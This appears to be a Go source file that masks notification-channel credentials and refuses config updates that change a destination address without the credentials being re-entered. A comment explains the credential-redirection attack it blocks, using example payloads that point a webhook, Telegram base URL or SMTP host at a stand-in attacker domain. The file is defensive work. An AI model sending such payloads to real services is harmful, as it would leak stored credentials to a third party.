package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix for a masked value. When the API echoes
// credentials, it replaces the real content with a value carrying this prefix, and when
// the update endpoint receives a value with this prefix it understands "keep the stored
// value unchanged".
//
// A prefix is used rather than an empty string or some fixed constant so it can carry a
// bit of identifying information along the way (see MaskedValue), letting users tell
// "which robot this is" without having to paste the key again.
const MaskedPrefix = "__masked__"

// MaskedValue generates a masked value:
//
//	"__masked__"              the original is too short, no hint given
//	"__masked__:…ab12cd"      includes the last 6 characters of the original as an identifying hint
//
// Exposing only the last 6 characters is a deliberate choice: the identifying info of a
// Webhook URL is in its last segment (such as WeCom's key, Feishu's robot id), while the
// leading part is the same across robots and has no identifying value. The last 6
// characters aren't enough to reconstruct the credential, but are enough for the person
// configuring it to recognize "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e. echoed by the endpoint and
// left unmodified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with this channel's credential fields replaced
// by masked values.
//
// An unknown channel type returns an empty map rather than the original config — better
// for the UI to show "config unavailable" than to hand back all the raw content, which
// may contain credentials, when the channel type can't be recognized. Non-credential
// fields are kept as-is so the UI can display normally.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// A nested structure like headers is treated as one whole credential: judging
		// sub-key by sub-key would require each channel to declare another set of "which
		// sub-keys are credentials" rules, with complexity far exceeding the benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the target address changed, but the
// caller didn't declare its stance on the credential fields". It's returned rather than
// silently proceeding or silently dropping the credentials; see PrepareConfigUpdate for
// the reasoning.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys not explicitly declared
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "Target address (" + strings.Join(e.Changed, ", ") + ") has changed; please also re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + "): fill in new values, or explicitly leave empty to indicate credentials are no longer needed." +
		"The old credentials are only valid for the old address; continuing to use them hands them to the new address."
}

// PrepareConfigUpdate merges channel config and handles the security-sensitive case of
// a "target address change".
//
// It replaces a bare MergeConfig on the channel-update path, addressing this
// empirically viable route: the target address (where the message goes) and the
// credentials (what identity sends it) are two independent sets of fields, and MergeConfig
// keeps the stored value for every "unmentioned key". So anyone who can PATCH the channel
// can get the server to send the stored real credentials to an endpoint they control,
// just by **changing the address and saying nothing about the credentials**:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header goes out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<real token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → hands over username and password after STARTTLS
//
// This route is entirely silent and doesn't depend on a redirect (so refusing cross-host
// jumps can't block it), and it directly breaks through this package's masking goal —
// "credentials are never echoed back to the browser".
//
// The rule: as soon as some destination key is changed to a new value, the caller must
// explicitly declare its stance on **every** credential key:
//   - Give a new value → use the new value
//   - Explicitly pass an empty string → the field no longer needs a credential (keep the clear semantics)
//   - Echo the masked value back / simply omit the key → refuse
//
// The third is refused too because the meaning of a "masked value" is exactly "keep using
// the old credential", and the old credential is only valid for the old address. This
// deliberately doesn't "auto-drop the credentials" — for optional credential fields
// (webhook's headers, email's password) that would silently become "auth is gone but the
// endpoint returns 200", harder to debug than an error. Better to make the operator fill
// it in one more time.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("Channel type %q is not registered", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a non-string credential value (such as webhook's headers being an object)
	// embeds the mask literal, the caller has stuffed the "keep the original value"
	// sentinel inside the struct. MergeConfig only recognizes "string with the prefix"
	// as masked, so this shape would be stored as-is as a plain object — the database
	// really ends up with the literal "__masked__", later auth silently fails, and there
	// is no error at all. Better to refuse.
	//
	// This check must come **first**: when the address hasn't changed there's an early
	// return, so putting it after would only cover the "changed the address" path (the
	// first version placed it wrong this way, and the tests caught it directly).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that were actually changed. A masked value equals "no change".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// Address unchanged, do an ordinary merge (masked values keep the original, empty
		// strings clear, the rest overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// Address changed: require an explicit declaration for every credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers refuses submitting a mask sentinel embedded in a
// non-string structure.
//
// The masking mechanism assumes "the whole value is a string". For an object field like
// webhook's headers, you can only mask it wholesale (written as the string
// "__masked__") or submit it wholesale; stuffing the sentinel inside the object can
// neither express "keep unchanged" nor avoid being stored into the database as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("Field %s contains the mask marker %q: this field can only be left entirely empty (to keep the current value) or submitted entirely with a new value; a mask placeholder cannot be embedded inside the struct",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares whether two config values are equivalent. Comparing by JSON
// serialization also handles type differences along the way — the frontend submits the
// port as a number, while what's read back from the database is float64, and a direct ==
// would misjudge.
//
// "Empty" must be normalized before comparing: an empty string and "key absent" are the
// same state in this config model, because MergeConfig treats an empty string as an
// explicit clear and deletes the key directly. Without normalization, an optional
// destination field always left blank (Telegram's base_url is the only such field:
// leaving it blank uses the official address) would take this path —
//
//	create stores base_url:""  →  the first save has MergeConfig delete the key
//	→ on the second save incoming is "" while stored is missing the key, judged "address changed"
//	→ the credential is a masked value → 400 "the target address has changed, please also re-enter the credential fields"
//
// Every save after that fails, unless the user pastes the Bot Token again — even though
// they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue decides whether a config value is "empty". The standard must match
// MergeConfig's clear check (strings.TrimSpace(s) == ""), otherwise there's a gap where
// "MergeConfig thinks it should be deleted but sameConfigValue thinks it has a value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored, used for updating channel config.
//
// The rules:
//   - keys in incoming whose value is masked → keep stored's original (the user didn't change this field)
//   - keys in incoming whose value is an empty string → treated as an explicit clear, delete the key
//   - the other keys → overwrite with incoming's value
//   - keys present in stored but absent in incoming → keep (partial-update semantics)
//
// Whether an empty string counts as a "clear" must be explicit: the frontend form
// submits unfilled fields as empty strings, and if that were written as a valid value, a
// field left blank "to keep the original" would really be cleared. Here we choose an
// explicit clear, because when a user wants to clear a wrongly-set field they have no
// other way to express it (distinguishing "not provided" from "provided an empty value"
// would require dropping the field, but the UI has no use for that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unmodified, keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
